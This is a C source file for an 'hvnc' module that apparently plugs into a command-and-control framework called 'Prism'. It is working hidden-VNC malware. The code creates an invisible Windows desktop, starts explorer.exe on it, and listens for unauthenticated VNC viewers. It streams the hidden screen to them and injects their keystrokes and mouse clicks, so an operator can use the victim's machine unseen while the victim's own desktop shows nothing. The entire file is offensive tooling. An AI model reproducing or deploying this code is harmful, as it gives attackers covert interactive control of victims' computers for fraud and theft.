#include <winsock2.h>
#include "../../module_interface.h"
#include <ws2tcpip.h>
#include <stdio.h>
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "user32.lib")

// Hidden VNC — creates an invisible desktop, launches explorer.exe inside it,
// and streams the screen to a connected VNC viewer. The user's real desktop
// is untouched; the operator gets a full interactive GUI session.

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "hvnc",
    .description = "Hidden VNC — invisible desktop with remote GUI access"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

static HDESK   g_desktop = NULL;
static BOOL    g_running = FALSE;
static HANDLE  g_thread = NULL;
static SOCKET  g_listen = INVALID_SOCKET;
static char    g_desktop_name[64] = "PrismHidden";
static int     g_width = 1280;
static int     g_height = 800;

// Capture the hidden desktop as raw pixels
static PBYTE capture_frame(int* out_size) {
    HDESK old = GetThreadDesktop(GetCurrentThreadId());
    SetThreadDesktop(g_desktop);

    HDC hScreen = CreateDCA("DISPLAY", NULL, NULL, NULL);
    HDC hMem = CreateCompatibleDC(hScreen);
    HBITMAP hBmp = CreateCompatibleBitmap(hScreen, g_width, g_height);
    SelectObject(hMem, hBmp);
    BitBlt(hMem, 0, 0, g_width, g_height, hScreen, 0, 0, SRCCOPY);

    BITMAPINFOHEADER bi = { 0 };
    bi.biSize = sizeof(bi);
    bi.biWidth = g_width;
    bi.biHeight = -g_height; // top-down
    bi.biPlanes = 1;
    bi.biBitCount = 32; // BGRA
    bi.biCompression = BI_RGB;

    int row_bytes = g_width * 4;
    int pixel_size = row_bytes * g_height;
    PBYTE pixels = (PBYTE)HeapAlloc(GetProcessHeap(), 0, pixel_size);

    GetDIBits(hMem, hBmp, 0, g_height, pixels, (BITMAPINFO*)&bi, DIB_RGB_COLORS);

    DeleteObject(hBmp);
    DeleteDC(hMem);
    DeleteDC(hScreen);
    SetThreadDesktop(old);

    *out_size = pixel_size;
    return pixels;
}

// Minimal RFB (VNC) protocol implementation
// Just enough to display the desktop and relay input events

static BOOL rfb_handshake(SOCKET sock) {
    // Server sends version
    const char* version = "RFB 003.008\n";
    if (send(sock, version, 12, 0) != 12) return FALSE;

    // Client responds with version
    char client_ver[13];
    if (recv(sock, client_ver, 12, 0) != 12) return FALSE;

    // Security: none
    BYTE sec[] = { 1, 1 }; // 1 type, type=None
    send(sock, (char*)sec, 2, 0);

    // Client chooses security type
    BYTE chosen;
    if (recv(sock, (char*)&chosen, 1, 0) != 1) return FALSE;

    // SecurityResult: OK
    DWORD result = 0;
    send(sock, (char*)&result, 4, 0);

    // ClientInit (shared flag)
    BYTE shared;
    if (recv(sock, (char*)&shared, 1, 0) != 1) return FALSE;

    // ServerInit
    BYTE server_init[24 + 7];
    memset(server_init, 0, sizeof(server_init));
    // Framebuffer width/height (big-endian). g_width/g_height are int and
    // could be negative on misuse; mask + cast through (BYTE) so the
    // int→BYTE assignment doesn't warn.
    server_init[0] = (BYTE)((g_width  >> 8) & 0xFF);
    server_init[1] = (BYTE)( g_width        & 0xFF);
    server_init[2] = (BYTE)((g_height >> 8) & 0xFF);
    server_init[3] = (BYTE)( g_height       & 0xFF);
    // Pixel format: 32bpp, depth 24, big-endian=0, true-colour=1
    server_init[4] = 32;  // bits-per-pixel
    server_init[5] = 24;  // depth
    server_init[6] = 0;   // big-endian
    server_init[7] = 1;   // true-colour
    // R/G/B max (255 each)
    server_init[8] = 0; server_init[9] = 0xFF;   // red-max
    server_init[10] = 0; server_init[11] = 0xFF;  // green-max
    server_init[12] = 0; server_init[13] = 0xFF;  // blue-max
    // R/G/B shift
    server_init[14] = 16; // red-shift
    server_init[15] = 8;  // green-shift
    server_init[16] = 0;  // blue-shift
    // padding + name-length + name
    DWORD name_len = 5; // "Prism"
    server_init[20] = 0; server_init[21] = 0;
    server_init[22] = 0; server_init[23] = (BYTE)name_len;
    memcpy(server_init + 24, "Prism", 5);

    send(sock, (char*)server_init, 24 + 5, 0);
    return TRUE;
}

static void rfb_send_frame(SOCKET sock) {
    int pixel_size;
    PBYTE pixels = capture_frame(&pixel_size);
    if (!pixels) return;

    // FramebufferUpdate message
    BYTE header[4];
    header[0] = 0;    // message type: FramebufferUpdate
    header[1] = 0;    // padding
    header[2] = 0;    // number of rectangles (high)
    header[3] = 1;    // number of rectangles (low)
    send(sock, (char*)header, 4, 0);

    // Rectangle header: x=0, y=0, w, h, encoding=raw(0)
    // g_width/g_height are int (negative values are nonsensical here) but the
    // wire format is 16-bit big-endian. Narrow with an explicit cast so the
    // compiler doesn't warn about the implicit signed→unsigned conversion.
    BYTE rect[12];
    rect[0] = 0; rect[1] = 0;  // x
    rect[2] = 0; rect[3] = 0;  // y
    rect[4] = (BYTE)(g_width  >> 8); rect[5] = (BYTE)(g_width  & 0xFF); // width
    rect[6] = (BYTE)(g_height >> 8); rect[7] = (BYTE)(g_height & 0xFF); // height
    rect[8] = 0; rect[9] = 0; rect[10] = 0; rect[11] = 0; // encoding: raw

    send(sock, (char*)rect, 12, 0);
    send(sock, (char*)pixels, pixel_size, 0);

    HeapFree(GetProcessHeap(), 0, pixels);
}

static void rfb_handle_input(SOCKET sock, BYTE msg_type) {
    HDESK old = GetThreadDesktop(GetCurrentThreadId());
    SetThreadDesktop(g_desktop);

    if (msg_type == 4) {
        // KeyEvent: down(1) + pad(2) + key(4)
        BYTE kev[7];
        if (recv(sock, (char*)kev, 7, 0) != 7) { SetThreadDesktop(old); return; }
        BOOL down = kev[0];
        DWORD key = (kev[3] << 24) | (kev[4] << 16) | (kev[5] << 8) | kev[6];

        INPUT input = { 0 };
        input.type = INPUT_KEYBOARD;
        input.ki.wVk = (WORD)key;
        input.ki.dwFlags = down ? 0 : KEYEVENTF_KEYUP;
        SendInput(1, &input, sizeof(INPUT));

    } else if (msg_type == 5) {
        // PointerEvent: button_mask(1) + x(2) + y(2)
        BYTE pev[5];
        if (recv(sock, (char*)pev, 5, 0) != 5) { SetThreadDesktop(old); return; }
        BYTE buttons = pev[0];
        int x = (pev[1] << 8) | pev[2];
        int y = (pev[3] << 8) | pev[4];

        SetCursorPos(x, y);

        if (buttons & 0x01) {
            INPUT input = { 0 };
            input.type = INPUT_MOUSE;
            input.mi.dwFlags = MOUSEEVENTF_LEFTDOWN | MOUSEEVENTF_LEFTUP;
            SendInput(1, &input, sizeof(INPUT));
        }
        if (buttons & 0x04) {
            INPUT input = { 0 };
            input.type = INPUT_MOUSE;
            input.mi.dwFlags = MOUSEEVENTF_RIGHTDOWN | MOUSEEVENTF_RIGHTUP;
            SendInput(1, &input, sizeof(INPUT));
        }
    }

    SetThreadDesktop(old);
}

static DWORD WINAPI hvnc_session(LPVOID param) {
    SOCKET client = (SOCKET)(ULONG_PTR)param;

    if (!rfb_handshake(client)) {
        closesocket(client);
        return 1;
    }

    while (g_running) {
        fd_set fds;
        FD_ZERO(&fds);
        FD_SET(client, &fds);
        struct timeval tv = { 0, 50000 }; // 50ms poll

        if (select(0, &fds, NULL, NULL, &tv) > 0) {
            BYTE msg_type;
            int n = recv(client, (char*)&msg_type, 1, 0);
            if (n <= 0) break;

            switch (msg_type) {
            case 0: { // SetPixelFormat
                BYTE discard[19];
                recv(client, (char*)discard, 19, 0);
                break;
            }
            case 2: { // SetEncodings
                BYTE hdr[3];
                recv(client, (char*)hdr, 3, 0);
                int count = (hdr[1] << 8) | hdr[2];
                for (int i = 0; i < count; i++) {
                    BYTE enc[4];
                    recv(client, (char*)enc, 4, 0);
                }
                break;
            }
            case 3: { // FramebufferUpdateRequest
                BYTE req[9];
                recv(client, (char*)req, 9, 0);
                rfb_send_frame(client);
                break;
            }
            case 4: // KeyEvent
            case 5: // PointerEvent
                rfb_handle_input(client, msg_type);
                break;
            case 6: { // ClientCutText
                BYTE hdr[7];
                if (recv(client, (char*)hdr, 7, 0) != 7) break;
                DWORD text_len = (hdr[3] << 24) | (hdr[4] << 16) | (hdr[5] << 8) | hdr[6];
                // Cap + NULL-check — a malicious viewer could otherwise pass
                // text_len=0xFFFFFFFF, fail the HeapAlloc, and crash us on the
                // recv into a NULL buffer.
                if (text_len == 0 || text_len > 4096) break;
                char* discard = (char*)HeapAlloc(GetProcessHeap(), 0, text_len);
                if (!discard) break;
                recv(client, discard, text_len, 0);
                HeapFree(GetProcessHeap(), 0, discard);
                break;
            }
            }
        }
    }

    closesocket(client);
    return 0;
}

static DWORD WINAPI hvnc_listener(LPVOID param) {
    USHORT port = (USHORT)(ULONG_PTR)param;

    // Create hidden desktop
    g_desktop = CreateDesktopA(g_desktop_name, NULL, NULL, 0, GENERIC_ALL, NULL);
    if (!g_desktop) return 1;

    // Launch explorer on the hidden desktop
    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    si.lpDesktop = g_desktop_name;
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessA(NULL, "explorer.exe", NULL, NULL, FALSE,
                   0, NULL, NULL, &si, &pi);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    // Start VNC listener
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    g_listen = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    struct sockaddr_in addr = { 0 };
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons(port);

    if (bind(g_listen, (struct sockaddr*)&addr, sizeof(addr)) != 0 ||
        listen(g_listen, 2) != 0) {
        closesocket(g_listen);
        CloseDesktop(g_desktop);
        return 1;
    }

    while (g_running) {
        fd_set fds;
        FD_ZERO(&fds);
        FD_SET(g_listen, &fds);
        struct timeval tv = { 1, 0 };

        if (select(0, &fds, NULL, NULL, &tv) > 0) {
            SOCKET client = accept(g_listen, NULL, NULL);
            if (client != INVALID_SOCKET)
                CreateThread(NULL, 0, hvnc_session, (LPVOID)(ULONG_PTR)client, 0, NULL);
        }
    }

    closesocket(g_listen);
    CloseDesktop(g_desktop);
    g_desktop = NULL;
    WSACleanup();
    return 0;
}

// Args: "start [port] [WxH]" | "stop"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: start [port] [WxH] | stop";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[128];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char *cmd = strtok(input, " ");

    if (_stricmp(cmd, "start") == 0) {
        if (g_running) {
            const char* msg = "already running";
            *output_len = (DWORD)strlen(msg);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, msg, *output_len);
            return MOD_SUCCESS;
        }

        char *port_str = strtok(NULL, " ");
        char *res_str  = strtok(NULL, " ");
        USHORT port = port_str ? (USHORT)atoi(port_str) : 5900;

        if (res_str) {
            int w, h;
            if (sscanf(res_str, "%dx%d", &w, &h) == 2) {
                g_width = w;
                g_height = h;
            }
        }

        g_running = TRUE;
        g_thread = CreateThread(NULL, 0, hvnc_listener, (LPVOID)(ULONG_PTR)port, 0, NULL);

        char result[256];
        int len = wsprintfA(result,
            "hVNC started\n  port: %u\n  resolution: %dx%d\n  desktop: %s\n"
            "  connect with any VNC viewer",
            port, g_width, g_height, g_desktop_name);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;

    } else if (_stricmp(cmd, "stop") == 0) {
        g_running = FALSE;
        if (g_listen != INVALID_SOCKET) closesocket(g_listen);
        if (g_thread) {
            WaitForSingleObject(g_thread, 5000);
            CloseHandle(g_thread);
            g_thread = NULL;
        }
        const char* msg = "hVNC stopped";
        *output_len = (DWORD)strlen(msg);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, msg, *output_len);
        return MOD_SUCCESS;
    }

    const char* err = "unknown command";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
}
